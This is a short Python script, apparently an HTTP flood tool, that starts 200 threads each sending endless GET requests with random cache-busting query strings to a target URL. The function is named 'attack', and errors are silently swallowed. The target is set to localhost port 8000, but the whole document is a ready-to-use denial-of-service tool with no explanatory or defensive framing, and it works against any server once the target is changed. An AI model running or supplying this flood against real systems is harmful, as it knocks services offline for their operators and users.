import requests
import threading
import random
import string

TARGET = "http://127.0.0.1:8000"
THREADS = 200

def random_query():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=10))

def attack():

    while True:
        try:
            url = TARGET + "?q=" + random_query()
            requests.get(url, timeout=1)
        except:
            pass

for i in range(THREADS):
    t = threading.Thread(target=attack)
    t.daemon = True
    t.start()

input("Press Enter to stop...\n")